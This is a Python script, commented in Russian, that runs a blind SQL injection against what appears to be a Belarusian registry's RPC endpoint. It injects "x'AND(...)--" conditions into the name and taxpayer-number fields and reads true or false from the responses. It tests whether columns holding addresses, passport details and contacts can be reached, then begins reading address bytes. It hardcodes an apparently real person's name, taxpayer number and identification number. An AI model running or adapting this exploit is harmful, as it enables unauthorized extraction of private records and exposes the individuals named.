"""Режим поиска по идентификационному номеру (mode=12): в области запроса
появляются колонки декларации?

В режиме 10 приложение ищет по паре УНП+ФИО в реестре и отдаёт три поля.
В режиме 12 поиск идёт по идентификационному номеру (CLN) — значит запрос
идёт к декларациям, и их колонки (VPADRES, VPASSINF, VKONTAKT) могут быть
в области видимости. Тогда условие резко укорачивается: вместо подзапроса
достаточно `ASCII(SUBSTR(VPADRES,1))BETWEEN ...`, и чтение идёт быстро.
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_full as pf  # noqa: E402
import rows  # noqa: E402
from rpc import build_frame_v  # noqa: E402

CLN = '4270138B022PB8'
UNP = '100682474'
FIO = 'Лесковская Тамара Афанасьевна'


def ask(cond, slot, mode=12, doctype=12):
    """Проба в выбранном слоте DTO (fio или unp) режима mode."""
    payload = "x'AND(%s)--" % cond
    if slot == 'fio':
        frame = build_frame_v(ident=CLN, fio=payload, unp=UNP, mode=mode, doctype=doctype)
    else:
        frame = build_frame_v(ident=CLN, fio=FIO, unp=payload, mode=mode, doctype=doctype)
    st, data, elapsed = rows.post(frame, timeout=40)
    text = data.decode('utf8', 'replace')
    pf.STATS['requests'] += 1
    if st != 200:
        return 'HTTP %d' % st
    if '//OK[' in text:
        return True
    if 'ActionException' in text:
        return False
    return 'отказ: %s' % text[:80]


def main():
    started = time.time()
    pf.DEADLINE[0] = started + 160
    open(pf.LOGPATH, 'w').close()

    conds = [
        ('карточка по CLN (контроль)', '1=1'),
        ('VPADRES в области?', 'VPADRES IS NOT NULL'),
        ('VNAIMF в области?', 'VNAIMF IS NOT NULL'),
        ('VPASSINF в области?', 'VPASSINF IS NOT NULL'),
        ('VKONTAKT в области?', 'VKONTAKT IS NOT NULL'),
        ('CLN в области?', "CLN='4270138B022PB8'"),
        ('байт VPADRES (192-223)', 'ASCII(SUBSTR(VPADRES,1))BETWEEN 192 AND 223'),
    ]
    for slot in ('fio', 'unp'):
        for label, cond in conds:
            t0 = time.time()
            try:
                res = ask(cond, slot)
            except Exception as exc:
                res = 'ошибка %s' % str(exc)[:50]
            pf.log('%-6s %-26s %-22s %.1f s' % (slot, label, res, time.time() - t0))
    pf.log('время: %.1f s' % (time.time() - started))


if __name__ == '__main__':
    main()
